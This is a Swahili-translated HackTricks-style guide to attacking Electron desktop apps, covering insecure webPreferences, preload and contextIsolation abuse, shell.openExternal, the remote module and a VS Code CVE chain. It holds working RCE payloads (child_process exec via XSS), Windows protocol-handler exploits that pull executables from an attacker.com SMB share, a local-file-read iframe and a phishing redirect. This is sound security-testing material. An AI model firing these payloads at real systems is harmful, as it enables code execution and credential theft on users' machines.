# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Programu za Kompyuta za Electron

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Utangulizi

Electron huunganisha mchakato mkuu wa **Node.js** wenye haki maalumu na michakato ya uonyeshaji ya **Chromium**. Electron si kivinjari cha wavuti: msimbo wa programu unaweza kutoa kwa makusudi uwezo kama vile kufikia mfumo wa faili na shell, kwa hiyo kupakia maudhui yasiyoaminika kunahitaji usanifu mkali zaidi wa mipaka ya usalama kuliko tovuti ya kawaida.<sup>[[21]](#references)</sup>

Msimbo wa programu ya Electron kwa kawaida hupakiwa katika kumbukumbu ya `.asar`. Itoe kabla ya kukagua msimbo chanzo:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

Faili ya `package.json` ya programu inabainisha sehemu yake kuu ya kuanzia. Faili hiyo kwa kawaida huunda madirisha ya renderer na kuweka mipangilio yake ya `webPreferences` inayoathiri usalama.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron ina aina mbili kuu za michakato:

- Mchakato Mkuu (una ufikiaji kamili wa NodeJS)
- Mchakato wa Renderer (unapaswa kuwa na ufikiaji wenye vikwazo kwa NodeJS kwa sababu za usalama)

![Programu za Kompyuta za Electron - Utangulizi: Mchakato wa Renderer (unapaswa kuwa na ufikiaji wenye vikwazo kwa NodeJS kwa sababu za usalama)](<../../images/image (182).png>)

**Mchakato wa renderer** utakuwa dirisha la kivinjari linalopakia faili:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

**Mchakato mkuu** husanidi kila mchakato wa renderer, kwa kawaida wakati wa kuunda `BrowserWindow`. Mipangilio salama hupunguza uwezekano wa udhibiti wa renderer kuvamiwa na kutumiwa kutekeleza msimbo wa asili, lakini haifanyi maudhui yasiyoaminika kuwa salama yenyewe.<sup>[[21]](#references)[[22]](#references)</sup>

Kagua angalau mipangilio hii ya renderer:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** ni `false` kwa chaguo-msingi. Kuiwezesha huipa JavaScript ya renderer ufikiaji wa API za Node.js na pia huzima sandbox ya renderer hiyo.
- **`contextIsolation`** ni `true` kwa chaguo-msingi. Hutenganisha muktadha wa JavaScript wa ukurasa na muktadha unaotumiwa na script za preload na vipengele vya ndani vya Electron.
- **`preload`** haina njia ya faili ya chaguo-msingi. Script ya preload iliyosanidiwa huendeshwa kabla ya script za ukurasa na inaweza kutoa ufikiaji wa API zenye wigo finyu kupitia `contextBridge`.
- **`sandbox`** ni `true` kwa chaguo-msingi tangu Electron 20. Huzuia ufikiaji wa renderer kwa rasilimali za mfumo wa uendeshaji; kuweka `nodeIntegration: true` huizima.
- **`nodeIntegrationInWorker`** ni `false` kwa chaguo-msingi na hudhibiti ujumuishaji wa Node.js katika Web Workers.
- **`nodeIntegrationInSubFrames`** ni `false` kwa chaguo-msingi.
  - Ikiwa **`nodeIntegration`** **imewezeshwa**, hii ingeruhusu matumizi ya **API za Node.js** katika kurasa za wavuti ambazo **zimepakiwa ndani ya iframe** katika programu ya Electron.
  - Ikiwa **`nodeIntegration`** **imezimwa**, basi script za preload zitapakiwa ndani ya iframe

Mfano wa usanidi:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Baadhi ya **payload za RCE** kutoka [hapa](https://7as.es/electron/nodeIntegration_rce.txt):<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Kushughulikia madirisha ibukizi katika mionekano ya awali iliyopachikwa

Programu ya Electron inapopachika HTML inayoweza kutekeleza skripti na kurekebisha `window.open` katika mwonekano wa awali pekee, fremu mtoto iliyoundwa hivi karibuni bado inaweza kutoa ufikiaji wa API ya madirisha ibukizi ambayo haijarekebishwa. Katika programu ya ChatGPT Classic iliyoripotiwa, mwito huo ulifungua dirisha ibukizi bila kitendo cha mtumiaji. Hili lilihusu programu hiyo pekee, na mwonekano wa awali ulirekebishwa baadaye. Tazama [mbinu ya dirisha ibukizi la fremu mtoto](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) kwa masharti ya awali ya sandbox na mfano.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Kunasa trafiki

Rekebisha usanidi wa start-main na uongeze matumizi ya proxy kama vile:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Ufuatiliaji tuli wa mpaka kutoka ASAR hadi msimbo asilia kwa kutumia REA

**REA** inaweza kusoma ASAR au saraka ya programu iliyotolewa bila kutekeleza msimbo wake wa kuanzisha JavaScript. Grafu yake ya programu hurekodi sehemu za kuingilia za vifurushi, moduli zilizojumuishwa, mipangilio ya `BrowserWindow` na preload, washiriki wa `contextBridge`, usajili wa IPC, maombi ya native add-on na utambulisho wa source map. Hii hutoa mahali pa kuanzia kufuatilia uwezo unaopatikana kwa renderer hadi kwenye handler yenye mapendeleo katika main process.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Kwa mfuatano halisi wa kipengele, pitisha rekodi kamili ya Evidence kama `application` na ubadilishe seed kwa ile iliyoonekana kwenye lengo:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Mtiririko huo huo wa `trace_application_feature` pia hukubali kama kianzio API member, IPC channel au module iliyobainika iliyoonekana. Linganisha njia ya handler inayopatikana, candidates za validation na ukabidhiano kwa native code na maeneo ya source yaliyorudishwa. `invoke` ya renderer huoanishwa tu na candidate moja ya kipekee ya `ipcMain.handle`/`handleOnce` kwenye channel ileile iliyoandikwa wazi; vivyo hivyo, `send` huhitaji candidate moja ya kipekee ya `ipcMain.on`/`once`/`addListener`. Handlers za dynamic au zinazojirudia hubaki bila kutatuliwa. `.node` member iliyoombwa si native export iliyothibitishwa; Evidence ya Hopper/Ghidra inayolingana lazima iwe na artifact digest ileile kabla ya kufikia hitimisho hilo. Pia, uwezekano wa kufikiwa kwa njia kulingana na uchanganuzi tuli hauthibitishi kwamba njia hiyo ilitekelezwa.<sup>[[24]](#references)[[25]](#references)</sup>

Kwa mpaka wa uaminifu kati ya renderer na main na validation ya handler, angalia [RCE ya Electron contextIsolation kupitia IPC](electron-contextisolation-rce-via-ipc.md).

Kwa uchunguzi wa ziada wa native unaotegemea provider, angalia [Zana za Reverse Engineering na Mbinu za Msingi](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Sehemu zinazoweza kushambuliwa za auto-update ya Electron

Kwa uadilifu wa release feed, rollback, mkanganyiko wa signed-channel na TOCTOU ya staging file, angalia [Mipaka ya uaminifu ya auto-update ya Electron](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Kuingiza Code Kwenye Electron ya Ndani

Ukiwa na uwezo wa kuandika kwenye app iliyosakinishwa au kutumia instrumentation, angalia [Kuingiza code kwenye Electron ya ndani na kubadilisha snapshots](electron-local-code-injection-and-snapshot-tampering.md) kwa njia za ASAR/main-process na V8 snapshot, pamoja na viungo vinavyohusu kila OS.

## RCE: XSS + nodeIntegration

Ikiwa **nodeIntegration** imewekwa kuwa **on**, JavaScript ya ukurasa wa wavuti inaweza kutumia vipengele vya Node.js kwa urahisi kwa kuita tu `require()`. Kwa mfano, hivi ndivyo unavyoweza kuendesha programu ya calc kwenye Windows:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

Skripti iliyoonyeshwa katika mpangilio huu h**upakiwa kabla ya skripti nyingine kwenye renderer**, kwa hivyo ina **ufikiaji usio na kikomo wa API za Node**:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Kwa hiyo, script inaweza kusafirisha node-features kwenye kurasa:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **Ikiwa `contextIsolation` imewashwa, hii haitafanya kazi**

## RCE: XSS + contextIsolation

_**contextIsolation**_ huanzisha **miktadha iliyotenganishwa kati ya script za ukurasa wa wavuti na msimbo wa ndani wa JavaScript wa Electron** ili utekelezaji wa JavaScript wa kila msimbo usiathiri ule wa mwingine. Hiki ni kipengele muhimu ili kuondoa uwezekano wa RCE.

Ikiwa miktadha haijatenganishwa, mshambuliaji anaweza:

1. Kutekeleza **JavaScript yoyote katika renderer** (XSS au kuelekeza kwenye tovuti za nje)
2. **Kubadilisha method iliyojengewa ndani** inayotumiwa katika preload au msimbo wa ndani wa Electron na kuweka function yake mwenyewe
3. **Kusababisha** matumizi ya **function iliyobadilishwa**
4. RCE?

Kuna sehemu 2 ambako method zilizojengewa ndani zinaweza kubadilishwa: Katika msimbo wa preload au katika msimbo wa ndani wa Electron:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Kukwepa tukio la kubofya

Ikiwa kuna vizuizi vinavyotumika unapobofya kiungo, huenda ukaweza kuviepuka kwa **kubofya kwa kitufe cha kati** badala ya kubofya kwa kawaida kwa kitufe cha kushoto

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>RCE kupitia shell.openExternal

Kwa maelezo zaidi kuhusu mifano hii, angalia [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) na [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Unaposambaza programu ya kompyuta ya mezani ya Electron, ni muhimu kuhakikisha kuwa mipangilio ya `nodeIntegration` na `contextIsolation` ni sahihi. Inafahamika kwamba **utekelezaji wa msimbo wa mbali upande wa mteja (RCE)** unaolenga skripti za preload au msimbo asilia wa Electron kutoka kwenye mchakato mkuu unazuiwa ipasavyo mipangilio hii inapowekwa.

Mtumiaji anapoingiliana na viungo au kufungua madirisha mapya, visikilizaji maalumu vya matukio huanzishwa, navyo ni muhimu kwa usalama na utendakazi wa programu:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Listeners hizi **hubadilishwa na programu ya desktop** ili kutekeleza **mantiki yake ya biashara**. Programu hutathmini ikiwa kiungo kinachofunguliwa kinapaswa kufunguliwa ndani ya programu au katika kivinjari cha wavuti cha nje. Uamuzi huu kwa kawaida hufanywa kupitia function, `openInternally`. Ikiwa function hii itarudisha `false`, inaonyesha kuwa kiungo kinapaswa kufunguliwa nje ya programu kwa kutumia function ya `shell.openExternal`.

**Hii hapa ni pseudocode iliyorahisishwa:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Mbinu bora za usalama za Electron JS zinashauri kutokubali maudhui yasiyoaminika kupitia function ya `openExternal`, kwa kuwa hilo linaweza kusababisha RCE kupitia protocols mbalimbali. Mifumo ya uendeshaji hutumia protocols tofauti zinazoweza kusababisha RCE. Kwa mifano ya kina na maelezo zaidi kuhusu mada hii, unaweza kurejelea [nyenzo hii](https://positive.security/blog/url-open-rce#windows-10-19042), ambayo inajumuisha mifano ya protocols za Windows zinazoweza kutumia udhaifu huu.<sup>[[10]](#references)</sup>

Katika macos, function ya `openExternal` inaweza kutumiwa kutekeleza amri zozote, kama katika `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Mifano ya matumizi mabaya ya protocols za Windows ni pamoja na:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + preload IPC yenye udhaifu + shell.openExternal

Udhaifu huu unaweza kupatikana katika **[ripoti hii](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**.<sup>[[11]](#references)</sup>

**webviewTag** ni **kipengele kilichoacha kutumika** kinachoruhusu matumizi ya **NodeJS** katika **mchakato wa renderer**. Kipengele hiki kinapaswa kuzimwa kwa sababu kinaruhusu kupakia script ndani ya muktadha wa preload kama hivi:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Kwa hiyo, mshambuliaji anayefaulu kupakia ukurasa wowote anaweza kutumia tag hiyo **kupakia preload script yoyote**.

Kisha preload script hiyo ilitumiwa vibaya kuita **huduma ya IPC yenye udhaifu (`skype-new-window`)** ambayo ilikuwa ikiita ikiita **`shell.openExternal`** ili kupata RCE:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Kusoma Faili za Ndani: XSS + contextIsolation

**Kuzima `contextIsolation` huwezesha matumizi ya tagi za `<webview>`**, zinazofanana na `<iframe>`, kusoma na kutoa faili za ndani. Mfano uliotolewa unaonyesha jinsi ya kutumia udhaifu huu kusoma maudhui ya faili za ndani:<sup>[[2]](#references)</sup>

![RCE: webviewTag + preload IPC yenye udhaifu + shell.openExternal - Kusoma Faili za Ndani: XSS + contextIsolation: Kuzima contextIsolation huwezesha matumizi ya tagi, zinazofanana na nyingine, kwa...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Zaidi ya hayo, mbinu nyingine ya **kusoma faili ya ndani** inaelezwa, ikiangazia udhaifu mkubwa wa usomaji wa faili za ndani katika programu ya kompyuta ya mezani ya Electron. Hii inahusisha kuingiza skripti ili kutumia udhaifu wa programu na kutoa data:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + Chromium ya Zamani**

Ikiwa toleo la **Chromium** lililojumuishwa kwenye programu ni la zamani na lina udhaifu unaojulikana, huenda ikawezekana kulitumia vibaya na kugeuza XSS kuwa RCE.<sup>[[20]](#references)</sup>\
Unaweza kuona mfano katika **makala hii**: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**Uhadaa wa XSS kwa Kukwepa regex ya URL ya Ndani**

Ukipata XSS lakini **huwezi kusababisha RCE au kuiba faili za ndani**, bado unaweza kujaribu **kuiba taarifa za kuingia kupitia uadaa**.<sup>[[1]](#references)</sup>

Kwanza, kagua msimbo wa frontend ili kubaini kinachotokea URL mpya inapofunguliwa:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

Mwito wa **`openInternally`** huamua ikiwa kiungo cha jukwaa kitafunguka katika **dirisha la programu ya kompyuta** au ikiwa rasilimali ya mhusika mwingine itafunguka katika kivinjari cha mfumo.

Ikiwa regex ya orodha ya URL zinazoruhusiwa ya kitendakazi hicho inaweza kukwepwa—kwa mfano, kwa sababu nukta katika jina la mwenyeji hazikuepuliwa—mshambuliaji anaweza kutumia vibaya XSS kufungua kidokezo cha kuingiza vitambulisho kinachoonekana kuaminika kwenye miundombinu anayodhibiti mshambuliaji:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>Itifaki ya `file://`

Kama ilivyoelezwa katika [mwongozo wa usalama wa Electron](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols), kurasa zinazoendeshwa kwa **`file://`** hupewa ufikiaji mpana wa faili. Kwa hiyo, **XSS inaweza kutumiwa kupakia faili zozote** kutoka kwenye mashine ya mtumiaji. **Itifaki maalum** iliyoundwa ipasavyo inaweza kuzuia ufikiaji kwa mkusanyiko maalum wa faili.<sup>[[21]](#references)</sup>

Kwa njia tofauti ya kukwepa mipaka ya faili kupitia muktadha wa worker katika hakikisho za msaidizi wa desktop, angalia [mipaka ya uaminifu ya kivinjari kilichopachikwa katika msaidizi wa AI](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## <span class="translation-source-anchor" id="remote-module"></span>Moduli ya Remote

Moduli ya Electron Remote huruhusu **michakato ya renderer kufikia API za mchakato mkuu**, na hivyo kuwezesha mawasiliano ndani ya programu ya Electron. Hata hivyo, kuwezesha moduli hii huleta hatari kubwa za usalama. Hupanua eneo la programu linaloweza kushambuliwa, na kuifanya iwe rahisi zaidi kuathiriwa na udhaifu kama vile mashambulizi ya cross-site scripting (XSS).

> [!TIP]
> Ingawa moduli ya **remote** huonyesha baadhi ya API kutoka mchakato mkuu kwa michakato ya renderer, si rahisi kupata RCE kwa kutumia vibaya vipengele hivyo pekee. Hata hivyo, vipengele hivyo vinaweza kufichua taarifa nyeti.

> [!WARNING]
> Programu nyingi ambazo bado zinatumia moduli ya remote hufanya hivyo kwa namna ambayo **inahitaji NodeIntegration iwe imewezeshwa** katika mchakato wa renderer, jambo ambalo ni **hatari kubwa sana ya usalama**.

Moduli ya `remote` iliyojengewa ndani ya Electron ilitangazwa kuwa imepitwa na wakati na baadaye ikaondolewa; programu ambazo bado zinahitaji mfumo wake zinaweza kutumia kifurushi tofauti cha `@electron/remote`. Kwa sababu ya athari zake kwa usalama na utendaji, epuka kufichua uwezo wa aina ya remote kwa michakato ya renderer isiyoaminika.

Kwa `@electron/remote`, lazima kwanza **ianzishwe katika mchakato mkuu**:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Kisha mchakato wa renderer unaweza kuingiza vitu kutoka kwenye moduli:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

**[Chapisho la blogu](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** linaonyesha baadhi ya **vitendaji** vya kuvutia vinavyopatikana kupitia kipengee **`app`** kutoka kwenye moduli ya remote:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Huwasha upya** programu kwa **kufunga** instance ya sasa na **kuanzisha** mpya. Ni muhimu kwa **masasisho ya programu** au **mabadiliko makubwa ya hali**.
- **`app.setAppLogsPath([path])`**  
   - **Hubainisha** au **huunda** saraka ya kuhifadhi **kumbukumbu za programu**. Kumbukumbu hizo zinaweza **kurejeshwa** au **kubadilishwa** kwa kutumia **`app.getPath()`** au **`app.setPath(pathName, newPath)`**.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Husajili** faili tendaji ya sasa kuwa **kishughulikiaji chaguomsingi** cha **itifaki** iliyobainishwa. Unaweza kutoa **njia maalumu** na **hoja** ikihitajika.
- **`app.setUserTasks(tasks)`**  
   - **Huongeza** kazi kwenye **kategoria ya Tasks** katika **Jump List** (kwenye Windows). Kila kazi inaweza kudhibiti jinsi programu **inavyoanzishwa** au **hoja** zinazopitishwa.
- **`app.importCertificate(options, callback)`**  
   - **Huleta** **cheti cha PKCS#12** kwenye **hifadhi ya vyeti** ya mfumo (Linux pekee). **Callback** inaweza kutumika kushughulikia matokeo.
- **`app.moveToApplicationsFolder([options])`**  
   - **Huhamisha** programu hadi kwenye **folda ya Applications** (kwenye macOS). Husaidia kuhakikisha **usakinishaji wa kawaida** kwa watumiaji wa Mac.
- **`app.setJumpList(categories)`**  
   - **Huweka** au **huondoa** **Jump List maalumu** kwenye **Windows**. Unaweza kubainisha **kategoria** ili kupanga jinsi kazi zinavyoonekana kwa mtumiaji.
- **`app.setLoginItemSettings(settings)`**  
   - **Husanidi** **faili tendaji** zinazozinduliwa wakati wa **kuingia kwenye mfumo**, pamoja na **chaguo** zake (macOS na Windows pekee).
  
Mfano:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>Moduli ya systemPreferences

**API kuu** ya kufikia mapendeleo ya mfumo na **kutoa matukio ya mfumo** katika Electron. Mbinu kama **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault**, na **setUserDefault** zote ni **sehemu ya** moduli hii.

**Mfano wa matumizi:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* **Husikiliza** **arifa asilia za macOS** kwa kutumia NSDistributedNotificationCenter.  
* Kabla ya **macOS Catalina**, ungeweza kunasa **arifa zote** zinazosambazwa kwa kupitisha **nil** kwa CFNotificationCenterAddObserver.  
* Baada ya **Catalina / Big Sur**, programu zilizo kwenye sandbox bado zinaweza **kujisajili** kupokea **matukio mengi** (kwa mfano, **kufungwa/kufunguliwa kwa skrini**, **kuunganishwa kwa vifaa vya hifadhi**, **shughuli za mtandao**, n.k.) kwa kusajili arifa **kwa jina**.

### **getUserDefault / setUserDefault**

* **Huunganishwa** na **NSUserDefaults**, ambayo huhifadhi mapendeleo ya **programu** au ya **jumla** kwenye macOS.
    
* **getUserDefault** inaweza **kupata** taarifa nyeti, kama vile **maeneo ya faili zilizotumiwa hivi karibuni** au **eneo la kijiografia la mtumiaji**.
    
* **setUserDefault** inaweza **kubadilisha** mapendeleo haya, na huenda ikaathiri **usanidi** wa programu.
    
* Katika **matoleo ya zamani ya Electron** (kabla ya v8.3.0), ni **seti ya kawaida** pekee ya NSUserDefaults iliyokuwa **inaweza kufikiwa**.

## Shell.showItemInFolder

Kitendakazi hiki huonyesha faili iliyotolewa katika kidhibiti faili. Kwenye mifumo na matoleo yaliyoathiriwa, mwingiliano huo **ungeweza kutekeleza faili kiotomatiki**.

Kwa taarifa zaidi, angalia [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>Sera ya Usalama wa Maudhui

Programu za Electron zinapaswa kuwa na **Sera ya Usalama wa Maudhui (CSP)** ili **kuzuia mashambulizi ya XSS**. **CSP** ni **kiwango cha usalama** kinachosaidia **kuzuia** **utekelezaji** wa **msimbo usioaminika** kwenye kivinjari.

Kwa kawaida **husanidiwa** katika faili ya **`main.js`** au katika kiolezo cha **`index.html`**, huku CSP ikiwa ndani ya **tagi ya meta**.

Kwa taarifa zaidi, angalia:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: CSP ya webview + uaminifu kwa postMessage + upakiaji wa faili ya ndani (VS Code 1.63)

Msururu huu uliotokea katika hali halisi uliathiri Visual Studio Code 1.63 (CVE-2021-43908) na unaonyesha jinsi XSS moja inayotokana na markdown ndani ya webview inaweza kupandishwa hadi kuwa RCE kamili wakati CSP, postMessage na vidhibiti vya scheme vimesanidiwa vibaya. PoC inayopatikana hadharani: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Muhtasari wa msururu wa shambulizi
- XSS ya kwanza kupitia CSP ya webview: CSP iliyozalishwa ilijumuisha `style-src 'self' 'unsafe-inline'`, ikiruhusu kuingiza msimbo kupitia mitindo ya ndani katika muktadha wa `vscode-webview://`. Payload ilituma taarifa kwa `/stealID` ili kutoa extensionId ya webview inayolengwa.
- Kuunda URL ya webview inayolengwa: Kutumia ID iliyovuja kuunda `vscode-webview://<extensionId>/.../<publicUrl>`.
- XSS ya pili kupitia uaminifu kwa postMessage: Webview ya nje iliamini `window.postMessage` bila ukaguzi mkali wa asili/aina na ilipakia HTML ya mshambuliaji ikiwa na `allowScripts: true`.
- Upakiaji wa faili ya ndani kupitia uandishi upya wa scheme/njia: Payload iliandika upya `file:///...` kuwa `vscode-file://vscode-app/...` na kubadilisha `exploit.md` na `RCE.html`, ikitumia vibaya uthibitishaji dhaifu wa njia kupakia rasilimali ya ndani yenye upendeleo.
- RCE katika muktadha unaoruhusu Node: HTML iliyopakiwa ilitekelezwa ikiwa na ufikiaji wa API za Node, na hivyo kuwezesha utekelezaji wa amri za OS.

Mfano wa mbinu ya msingi ya RCE katika muktadha wa mwisho
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

Masomo yanayohusiana kuhusu masuala ya uaminifu ya postMessage:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: mikato bandia ya webview + madaraja ya amri za viendelezi yanayofafanuliwa kwa tamko

Aina nyingine ya kutoroka kutoka kwenye webview ya VS Code ilijitokeza Juni 2026: **JavaScript isiyoaminika ndani ya webview ya notebook au onyesho la awali ingeweza kuunda mikato ya jumla yenye marupurupu** kwa sababu preload ya webview ilipeleka data ya `keydown` kwa workbench ya host, nayo host ikaichukulia kama ingizo halisi la mtumiaji.<sup>[[14]](#references)</sup>

Hii ni sehemu ya historia pana ya mashambulizi dhidi ya mipaka ya uaminifu katika IDE, ambapo maudhui yanayodhibitiwa na mradi hufikia vipengele vya editor vyenye marupurupu.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Kushindwa kwa mpaka wa uaminifu

